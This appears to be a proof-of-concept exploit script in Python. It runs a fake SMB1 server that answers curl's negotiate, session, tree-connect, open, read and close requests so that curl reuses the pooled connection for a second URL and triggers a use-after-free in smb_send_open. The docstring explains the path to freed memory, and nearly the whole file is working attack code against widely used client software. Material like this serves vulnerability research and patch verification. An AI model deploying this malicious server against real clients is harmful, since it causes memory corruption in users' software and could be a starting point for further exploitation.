#!/usr/bin/env python3
"""
Minimal fake SMB1 server that handles a complete read transfer so that
curl reuses the connection for the second URL, triggering the UAF in
smb_send_open (CWE-416).

The UAF path:
  1. First URL: negotiate, setup, tree-connect, open, read, close, tree-disc
     -> connection goes back to pool
  2. Second URL: smb_setup_connection() creates new smbc->share + req->path
     pointing into it.  Connection matching finds the pooled conn, so the
     freshly created connection struct is freed (Curl_conn_free) which calls
     smb_conn_dtor -> frees smbc->share -> req->path dangles.
  3. smb_request_state -> smb_send_open -> strlen(req->path) reads freed mem.
"""

import socket
import struct
import threading
import sys

# ─── NetBIOS helpers ─────────────────────────────────────────────────────────

def nb_wrap(data):
    """Wrap SMB data in a 4-byte NetBIOS session header."""
    return b'\x00' + struct.pack('>I', len(data))[1:] + data

def nb_read(sock):
    """Read one NetBIOS-framed message."""
    hdr = b''
    while len(hdr) < 4:
        chunk = sock.recv(4 - len(hdr))
        if not chunk:
            return None
        hdr += chunk
    length = struct.unpack('>I', b'\x00' + hdr[1:4])[0]
    if length == 0:
        return b''
    buf = b''
    while len(buf) < length:
        chunk = sock.recv(length - len(buf))
        if not chunk:
            return None
        buf += chunk
    return buf

# ─── SMB1 response builders ─────────────────────────────────────────────────

def smb_hdr(command, status=0, flags=0x88, flags2=0xc003,
            tid=0, pid=0, uid=0, mid=0):
    """32-byte SMB1 header (magic through mid)."""
    return struct.pack('<4s B I B H H 8s H H H H H',
        b'\xffSMB', command, status, flags, flags2,
        0,              # pid_high
        b'\x00'*8,      # signature
        0,              # pad
        tid, pid, uid, mid)

def negotiate_resp(mid):
    hdr = smb_hdr(0x72, mid=mid)
    words = struct.pack('<B H B H H I I I I Q h B',
        17, 0, 0x03, 50, 1, 16644, 65536, 0, 0x0000f3f9, 0, 0, 8)
    challenge = b'\x11\x22\x33\x44\x55\x66\x77\x88'
    domain    = b'WORKGROUP\x00'
    bc = struct.pack('<H', len(challenge) + len(domain))
    return hdr + words + bc + challenge + domain

def session_setup_resp(mid, uid=100):
    hdr = smb_hdr(0x73, mid=mid, uid=uid)
    words = struct.pack('<B B B H H', 3, 0xFF, 0, 0, 0x0001)
    extra = b'Unix\x00Samba\x00WORKGROUP\x00'
    bc = struct.pack('<H', len(extra))
    return hdr + words + bc + extra

def tree_connect_resp(mid, tid=1):
    hdr = smb_hdr(0x75, mid=mid, tid=tid)
    words = struct.pack('<B B B H H', 3, 0xFF, 0, 0, 0x0001)
    svc  = b'A:\x00'
    fs   = b'NTFS\x00'
    bc = struct.pack('<H', len(svc) + len(fs))
    return hdr + words + bc + svc + fs

def nt_create_resp(mid, tid=1, uid=100, fid=0x4000):
    """NT_CREATE_ANDX success with a small file."""
    hdr = smb_hdr(0xA2, mid=mid, tid=tid, uid=uid)
    file_size = 5  # "test\n"
    words = struct.pack('<B', 34)                         # word_count
    words += struct.pack('<B B H', 0xFF, 0, 0)            # andx
    words += struct.pack('<B', 0)                          # op_lock_level
    words += struct.pack('<H', fid)                        # fid
    words += struct.pack('<I', 1)                          # create_disposition
    words += struct.pack('<Q', 0)                          # create_time
    words += struct.pack('<Q', 0)                          # last_access_time
    words += struct.pack('<Q', 0)                          # last_write_time
    words += struct.pack('<Q', 0)                          # last_change_time
    words += struct.pack('<I', 0x20)                       # ext_file_attributes
    words += struct.pack('<Q', 4096)                       # allocation_size
    words += struct.pack('<Q', file_size)                   # end_of_file
    words += struct.pack('<H', 0)                          # file_type
    words += struct.pack('<H', 0)                          # device_state
    words += struct.pack('<B', 0)                          # directory
    bc = struct.pack('<H', 0)
    return hdr + words + bc

def read_resp(mid, tid=1, uid=100, payload=b'test\n'):
    """SMB_COM_READ_ANDX response."""
    hdr = smb_hdr(0x2E, mid=mid, tid=tid, uid=uid)
    wc = struct.pack('<B', 12)
    andx = struct.pack('<B B H', 0xFF, 0, 0)
    remaining = struct.pack('<H', 0)
    data_compaction = struct.pack('<H', 0)
    reserved1 = struct.pack('<H', 0)
    data_length = struct.pack('<H', len(payload))
    # data_offset: from start of SMB payload (after 4-byte NBT prefix in recv_buf)
    # SMB header payload = 32 bytes, wc(1) + 12 words * 2 bytes = 24, bc(2) = 59
    data_offset = struct.pack('<H', 59)
    high_data_length = struct.pack('<I', 0)
    reserved2 = b'\x00' * 6

    words_data = andx + remaining + data_compaction + reserved1 + \
                 data_length + data_offset + high_data_length + reserved2
    bc = struct.pack('<H', len(payload))
    return hdr + wc + words_data + bc + payload

def close_resp(mid, tid=1, uid=100):
    hdr = smb_hdr(0x04, mid=mid, tid=tid, uid=uid)
    return hdr + struct.pack('<B H', 0, 0)

def tree_disconnect_resp(mid, tid=1, uid=100):
    hdr = smb_hdr(0x71, mid=mid, tid=tid, uid=uid)
    return hdr + struct.pack('<B H', 0, 0)

def error_resp(command, mid, status=0xC0000022):
    hdr = smb_hdr(command, status=status, mid=mid)
    return hdr + struct.pack('<B H', 0, 0)

# ─── Client handler ─────────────────────────────────────────────────────────

def handle(conn, addr):
    print(f"[+] Connection from {addr}", flush=True)
    tid = 1
    uid = 100
    fid = 0x4000

    try:
        while True:
            data = nb_read(conn)
            if data is None or len(data) < 35:
                print(f"[-] Closed by {addr}", flush=True)
                break

            if data[:4] != b'\xffSMB':
                print(f"[-] Not SMB: {data[:4].hex()}", flush=True)
                break

            cmd = data[4]
            mid = struct.unpack_from('<H', data, 30)[0]

            if cmd == 0x72:      # Negotiate
                print(f"    Negotiate  mid={mid}", flush=True)
                conn.sendall(nb_wrap(negotiate_resp(mid)))

            elif cmd == 0x73:    # Session Setup
                print(f"    Setup      mid={mid}", flush=True)
                conn.sendall(nb_wrap(session_setup_resp(mid, uid=uid)))

            elif cmd == 0x75:    # Tree Connect
                print(f"    TreeConn   mid={mid} -> tid={tid}", flush=True)
                conn.sendall(nb_wrap(tree_connect_resp(mid, tid=tid)))
                tid += 1

            elif cmd == 0xA2:    # NT Create AndX
                print(f"    NTCreate   mid={mid} fid={fid:#x}", flush=True)
                conn.sendall(nb_wrap(nt_create_resp(mid, tid=tid-1, uid=uid, fid=fid)))
                fid += 1

            elif cmd == 0x2E:    # Read AndX
                print(f"    Read       mid={mid}", flush=True)
                conn.sendall(nb_wrap(read_resp(mid, tid=tid-1, uid=uid)))

            elif cmd == 0x04:    # Close
                print(f"    Close      mid={mid}", flush=True)
                conn.sendall(nb_wrap(close_resp(mid, tid=tid-1, uid=uid)))

            elif cmd == 0x71:    # Tree Disconnect
                print(f"    TreeDisc   mid={mid}", flush=True)
                conn.sendall(nb_wrap(tree_disconnect_resp(mid, tid=tid-1, uid=uid)))

            else:
                print(f"    ??? cmd=0x{cmd:02x} mid={mid}", flush=True)
                conn.sendall(nb_wrap(error_resp(cmd, mid)))

    except Exception as e:
        print(f"[!] Error {addr}: {e}", flush=True)
    finally:
        conn.close()
        print(f"[-] Disconnected {addr}", flush=True)

# ─── Main ───────────────────────────────────────────────────────────────────

def main():
    port = int(sys.argv[1]) if len(sys.argv) > 1 else 445
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    s.bind(('0.0.0.0', port))
    s.listen(5)
    print(f"[*] Fake SMB server on :{port}", flush=True)
    while True:
        c, a = s.accept()
        threading.Thread(target=handle, args=(c, a), daemon=True).start()

if __name__ == '__main__':
    main()
